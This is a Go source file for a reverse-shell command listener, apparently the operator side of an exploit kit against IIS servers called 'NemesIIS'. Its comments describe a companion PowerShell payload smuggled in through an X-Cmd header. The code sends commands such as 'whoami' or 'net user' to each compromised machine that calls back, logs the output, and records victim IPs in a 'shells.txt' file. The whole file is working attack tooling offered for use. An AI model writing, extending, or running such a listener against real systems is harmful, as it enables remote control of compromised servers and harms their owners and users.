// NemesIIS reverse-shell listener.
//
// Listens for TCP connections from the exploit's on-target payload. For every
// client that connects it:
//   1. sends the command (-command) terminated with "\n"
//   2. reads back everything the target returns until it closes (or the read
//      timeout expires) and logs it
//   3. appends the target's IP to -output the first time it is seen
//
// The payload that pairs with this (sent through the exploit's X-Cmd header as
// a PowerShell -enc command) connects, does ReadLine(), runs "cmd /c <line>",
// streams the output back, and closes - so the output appears in the logs here.
//
// Usage (Linux):
//   go build -o listener listener.go
//   ./listener -command "whoami"
//   ./listener -command "net user" -port 17777 -output shells.txt
package main

import (
	"flag"
	"io"
	"log"
	"net"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"
)

var (
	hostFlag    = flag.String("host", "0.0.0.0", "address to bind to")
	portFlag    = flag.Int("port", 17777, "port to bind to")
	echoCommand = flag.String("command", "whoami", "command sent to every client that connects")
	outputFlag  = flag.String("output", "shells.txt", "file collecting unique connecting IPs, one per line")
	readWait    = flag.Duration("read-timeout", 90*time.Second, "max wait for a client's output")
)

var (
	seenMu sync.Mutex
	seen   = map[string]bool{}
	fileMu sync.Mutex
)

func main() {
	flag.Parse()

	addr := *hostFlag + ":" + strconv.Itoa(*portFlag)
	listener, err := net.Listen("tcp", addr)
	if err != nil {
		log.Fatal(err)
	}
	defer listener.Close()

	log.Printf("listening on %s | command: %q | unique IPs -> %s", addr, *echoCommand, *outputFlag)

	for {
		conn, err := listener.Accept()
		if err != nil {
			// a bad accept must not take the listener down
			log.Printf("accept error: %v", err)
			time.Sleep(time.Second)
			continue
		}
		go handleConnection(conn)
	}
}

func handleConnection(conn net.Conn) {
	defer conn.Close()

	remote := conn.RemoteAddr().String()
	ip := remote
	if host, _, err := net.SplitHostPort(remote); err == nil {
		ip = host
	}

	// The payload blocks on ReadLine(), so the command must end with "\n".
	conn.SetWriteDeadline(time.Now().Add(10 * time.Second))
	if _, err := conn.Write([]byte(*echoCommand + "\n")); err != nil {
		log.Printf("[-] %s write failed: %v", remote, err)
		return
	}

	// Read everything the target sends back until it closes the connection.
	conn.SetReadDeadline(time.Now().Add(*readWait))
	out, err := io.ReadAll(conn)
	text := strings.TrimSpace(string(out))
	if err != nil && text == "" {
		log.Printf("[+] %s connected (no output read: %v)", remote, err)
	} else {
		log.Printf("[+] %s | %s", remote, text)
	}

	recordIP(ip)
}

// recordIP appends each unique IP to the output file exactly once; every
// connection is still logged above even for repeat visitors.
func recordIP(ip string) {
	seenMu.Lock()
	if seen[ip] {
		seenMu.Unlock()
		return
	}
	seen[ip] = true
	seenMu.Unlock()

	fileMu.Lock()
	defer fileMu.Unlock()
	f, err := os.OpenFile(*outputFlag, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		log.Printf("cannot open %s: %v", *outputFlag, err)
		return
	}
	defer f.Close()
	if _, err := f.WriteString(ip + "\n"); err != nil {
		log.Printf("cannot write %s: %v", *outputFlag, err)
	}
}
